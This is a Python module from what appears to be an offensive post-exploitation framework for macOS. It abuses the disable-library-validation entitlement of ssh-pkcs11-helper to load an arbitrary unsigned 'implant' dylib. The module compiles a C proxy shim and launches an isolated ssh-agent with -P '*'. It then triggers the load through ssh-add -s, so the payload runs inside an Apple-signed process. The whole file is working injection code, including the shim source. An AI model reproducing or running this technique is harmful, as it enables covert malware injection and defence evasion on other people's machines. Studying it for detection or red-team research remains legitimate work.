#!/usr/bin/env python3
"""Load a dylib into ssh-pkcs11-helper.

/usr/libexec/ssh-pkcs11-helper carries `com.apple.security.cs.disable-library-validation`
to true, so it dlopen()s an arbitrary unsigned dylib when a PKCS#11 provider is
loaded. The provider must export C_GetFunctionList to pass the load check, so
this module builds a tiny proxy with clang. The proxy exports that symbol and
its constructor dlopen()s the real `dylib` payload. The proxy is registered as
the provider of an isolated ssh-agent started with -P "*" (which permits any
provider path). `ssh-add -s <proxy>` makes the agent spawn ssh-pkcs11-helper,
whose dlopen() runs the payload constructors. The proxy exits the helper right
after the load, so the helper never does real PKCS#11 work. The payload may
also call exit() in its constructor to stop the helper immediately after the
load.

Run directly:
    python3 modules/post/migrate/ssh_pkcs11_helper.py /tmp/implant.dylib

Run via framework:
    python3 9bites_framework.py run post/migrate/ssh_pkcs11_helper dylib=/tmp/implant.dylib

Call from a module:
    from ninebites import run_module
    run_module("post/migrate/ssh_pkcs11_helper", dylib="/tmp/implant.dylib")
"""

import os
import stat
import subprocess
import sys
import tempfile
import time

sys.path.insert(
    0,
    os.path.join(os.path.dirname(os.path.abspath(__file__)),
                 "..", "..", "..", "lib"),
)
sys.dont_write_bytecode = True

from ninebites import ramdisk
from ninebites import (
    CLANG,
    SSH_ADD,
    SSH_AGENT,
    SSH_PKCS11_HELPER,
    log_info,
    log_success,
    log_warning,
    module_output,
)

NAME = "ssh_pkcs11_helper"
DESCRIPTION = "Load `dylib` into ssh-pkcs11-helper via an isolated ssh-agent."
AUTHOR = "Frederick Kaludis (@Coiffeur0x90)"

TIMEOUT = 60
ENV_VAR = "NINEBITES_PROXY_DYLIB"
MACHO_MAGICS = (
    b"\xca\xfe\xba\xbe", b"\xca\xfe\xba\xbf",  # fat
    b"\xfe\xed\xfa\xce", b"\xfe\xed\xfa\xcf",  # 32-bit
    b"\xce\xfa\xed\xfe", b"\xcf\xfa\xed\xfe",  # 64-bit
)
# The agent logs this when the helper dies while loading the provider,
# i.e. right after the payload constructors ran (the shim exits the helper).
LOADED_MARKER = "read from helper failed"

# Generic provider shim: passes the C_GetFunctionList presence check, loads
# the real payload from the environment at dlopen time, then exits the host
# so no real PKCS#11 work happens.
SHIM_SOURCE = """#include <dlfcn.h>
#include <stdlib.h>
#include <unistd.h>

void *C_GetFunctionList(void) { return (void *)0; }

__attribute__((constructor)) static void ninebites_proxy(void) {
    const char *payload = getenv("NINEBITES_PROXY_DYLIB");
    if (payload != NULL && payload[0] != '\\0') {
        dlopen(payload, RTLD_NOW | RTLD_GLOBAL);
    }
    _exit(0);
}
"""


def _check_dylib(dylib):
    raw = str(dylib).strip()
    if len(raw) >= 2 and raw[0] == raw[-1] and raw[0] in "\"'":
        raw = raw[1:-1]  # defensive: strip leftover matching quotes
    if not raw:
        raise ValueError("dylib is required, e.g. dylib=/tmp/implant.dylib")
    try:
        path = os.path.realpath(raw)
    except (TypeError, ValueError, OSError) as e:
        raise ValueError(f"invalid dylib path {raw!r}: {e}")
    try:
        info = os.lstat(path)
    except OSError:
        raise ValueError(f"dylib not found: {raw}")
    if not stat.S_ISREG(info.st_mode):
        raise ValueError(f"dylib is not a regular file: {path}")
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError as e:
        raise ValueError(f"dylib is not readable: {e}")
    if head not in MACHO_MAGICS:
        raise ValueError(f"dylib is not a Mach-O image: {path}")
    return path


def _build_shim(directory):
    """Compile the generic C_GetFunctionList provider shim."""
    source = os.path.join(directory, "ninebites_proxy.c")
    shim = os.path.join(directory, "ninebites_proxy.dylib")
    with open(source, "w", encoding="utf-8") as handle:
        handle.write(SHIM_SOURCE)
    proc = subprocess.run(
        [CLANG, "-dynamiclib", "-o", shim, source],
        capture_output=True,
        text=True,
        timeout=TIMEOUT,
        check=False,
    )
    if proc.returncode != 0 or not os.path.isfile(shim):
        raise RuntimeError(
            f"could not build the provider shim: "
            f"{(proc.stderr or proc.stdout).strip() or proc.returncode}"
        )
    return shim


@module_output(NAME)
def run(dylib=""):
    try:
        path = _check_dylib(dylib)
    except ValueError as e:
        log_warning(f"ssh-pkcs11-helper dylib: {e}")
        return {"ok": False, "error": str(e)}

    for tool, label in ((SSH_AGENT, "ssh-agent"), (SSH_ADD, "ssh-add"),
                        (SSH_PKCS11_HELPER, "ssh-pkcs11-helper"),
                        (CLANG, "clang")):
        if not os.path.isfile(tool) or not os.access(tool, os.X_OK):
            error = f"{label} is not available at {tool}"
            log_warning(f"ssh-pkcs11-helper dylib: {error}")
            return {"ok": False, "error": error}

    log_info(
        f"ssh-pkcs11-helper dylib: proxy-loading {path} via an isolated "
        "ssh-agent (-P *) and ssh-add -s"
    )
    agent = None
    log_handle = None
    mountpoint = None
    try:
        mountpoint, _created = ramdisk.ensure_ramdisk()
        with tempfile.TemporaryDirectory(
            prefix="9bites-pkcs11-", dir=mountpoint
        ) as tmp:
            shim = _build_shim(tmp)
            sock = os.path.join(tmp, "agent.sock")
            log_path = os.path.join(tmp, "agent.log")
            # The payload path travels through the agent's environment: the
            # agent spawns the helper, which inherits it.
            env = dict(os.environ)
            env[ENV_VAR] = path
            log_handle = open(log_path, "w", encoding="utf-8")
            agent = subprocess.Popen(
                [SSH_AGENT, "-d", "-a", sock, "-P", "*"],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=log_handle,
                env=env,
            )
            for _ in range(50):
                if os.path.exists(sock) or agent.poll() is not None:
                    break
                time.sleep(0.1)
            if not os.path.exists(sock):
                raise RuntimeError("isolated ssh-agent did not start")
            add_env = dict(os.environ)
            add_env["SSH_AUTH_SOCK"] = sock
            try:
                proc = subprocess.run(
                    [SSH_ADD, "-s", shim],
                    input="\n",
                    capture_output=True,
                    text=True,
                    timeout=TIMEOUT,
                    check=False,
                    env=add_env,
                )
                timed_out = False
            except subprocess.TimeoutExpired:
                proc = None
                timed_out = True
            agent.kill()
            agent.wait()
            agent = None
            log_handle.close()
            log_handle = None
            with open(log_path, "r", encoding="utf-8",
                      errors="replace") as handle:
                agent_log = handle.read()
    except (OSError, RuntimeError) as e:
        log_warning(f"ssh-pkcs11-helper dylib: {e}")
        return {"ok": False, "dylib": path, "error": str(e)}
    finally:
        if agent is not None:
            agent.kill()
            agent.wait()
        if log_handle is not None:
            log_handle.close()

    output = "" if proc is None else (proc.stderr or "") + (proc.stdout or "")
    # The agent spawns the helper, so the payload's exit code does not reach
    # ssh-add. Positive proof is the agent log: the helper died while
    # loading the provider (shim _exit after the payload dlopen, or the
    # payload constructor's own exit()). A trigger timeout also means the
    # helper was still busy with the loaded payload.
    loaded = timed_out or LOADED_MARKER in agent_log
    result = {
        "ok": loaded,
        "dylib": path,
        "shim": shim,
        "target": SSH_PKCS11_HELPER,
        "ramdisk": mountpoint,
        "dylib_loaded": loaded,
        "returncode": None if proc is None else proc.returncode,
        "output": "" if proc is None else proc.stdout,
        "stderr": "" if proc is None else proc.stderr,
        "agent_log": agent_log.strip().splitlines()[-5:],
    }
    if loaded:
        log_success(
            f"ssh-pkcs11-helper dylib: {path} loaded by {SSH_PKCS11_HELPER} "
            f"(spawned by isolated ssh-agent -P *) via {shim}"
        )
        result["note"] = (
            "payload constructors ran inside ssh-pkcs11-helper; the helper "
            "stopped right after the load"
        )
    else:
        log_warning(
            f"ssh-pkcs11-helper dylib: {SSH_PKCS11_HELPER} did not load "
            f"{path}: {output.strip()}"
        )
        result["error"] = output.strip() or "no helper load observed"
    return result


if __name__ == "__main__":
    run(dylib=sys.argv[1] if len(sys.argv) > 1 else "")
